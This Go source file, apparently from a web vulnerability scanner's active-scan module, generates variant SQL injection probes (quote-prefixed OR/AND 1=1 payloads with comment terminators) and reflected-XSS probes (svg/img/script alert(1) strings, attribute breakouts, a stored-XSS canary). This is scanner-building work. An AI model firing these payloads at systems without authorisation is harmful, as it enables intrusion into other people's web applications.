package activescan

// Payload variations. Backends differ in quoting, whitespace parsing and
// comment handling, so a single canonical payload (e.g. `' OR 1=1--`) misses
// targets that a variant (`''OR/**/1=1#`, `''' OR 1=1/*`) would hit. Checks
// generate bounded variation sets from a core payload instead of relying on
// one spelling. Analyzers stay strict (baseline-diff), so volume does not
// buy false positives.

// sqlCaseCycle maps each keyword to its case spellings, cycled deterministically.
var sqlCaseCycle = map[string][]string{
	"OR":  {"OR", "or", "Or"},
	"AND": {"AND", "and", "And"},
}

// sqlVariants expands canonical boolean cores across quote prefixes
// (' ” ”' "), whitespace spellings (space, /**/), keyword case (cycled
// deterministically) and terminators (-- -, #). Bounded at 48 payloads:
// 3 cores × 4 prefixes × 2 spaces × 2 terminators.
func sqlVariants() []string {
	cores := []struct{ kw, rest string }{
		{"OR", "1=1"},
		{"OR", "'1'='1"},
		{"AND", "1=1"},
	}
	prefixes := []string{"'", "''", "'''", `"`}
	spaces := []string{" ", "/**/"}
	terms := []string{"-- -", "#"}
	seen := map[string]bool{}
	var out []string
	for ci, core := range cores {
		for pi, prefix := range prefixes {
			for si, sp := range spaces {
				cases := sqlCaseCycle[core.kw]
				kw := cases[(pi+si+ci)%len(cases)]
				for _, term := range terms {
					s := prefix + sp + kw + sp + core.rest + " " + term
					if !seen[s] {
						seen[s] = true
						out = append(out, s)
					}
				}
			}
		}
	}
	return out
}

// xssVariants returns the L1 reflected-XSS probe set: a small owned core
// (tag × attribute), expanded over case, separator (space, slash, %20),
// quote breakouts and event-handler spellings.
func xssVariants() []string {
	bases := []string{
		`<svg onload=alert(1)>`,
		`<img src=x onerror=alert(1)>`,
		`<script>alert(1)</script>`,
		`<body onload=alert(1)>`,
		`<iframe src="javascript:alert(1)">`,
		`javascript:alert(1)`,
	}
	var out []string
	seen := map[string]bool{}
	add := func(s string) {
		if !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	for _, b := range bases {
		add(b)
	}
	// Case and separator variants of the highest-signal payloads.
	add(`<SVG ONLOAD=alert(1)>`)
	add(`<Svg OnLoad=alert(1)>`)
	add(`<svg/onload=alert(1)>`)
	add(`<svg%20onload=alert(1)>`)
	add(`<IMG SRC=x ONERROR=alert(1)>`)
	add(`<img src=x onerror="alert(1)">`)
	add(`<img src=x onerror='alert(1)'>`)
	add("<svg onload=\"alert(1)\">")
	add("<svg onload='alert(1)'>")
	// Attribute/string breakouts.
	add(`"><svg onload=alert(1)>`)
	add(`'><svg onload=alert(1)>`)
	add(`"><script>alert(1)</script>`)
	add(`'><script>alert(1)</script>`)
	add("`><svg onload=alert(1)>")
	add(`"><img src=x onerror=alert(1)>`)
	add(`'><img src=x onerror=alert(1)>`)
	// Canary-bearing probe for stored-XSS tracking (see Runner.OnCanary).
	add(`<svg onload=alert('vxcanary7f3a')>`)
	return out
}

// xssCanaryToken is embedded in one L1 probe so the passive scanner's stored
// reflection tracking can watch for it in later flows.
const xssCanaryToken = "vxcanary7f3a"
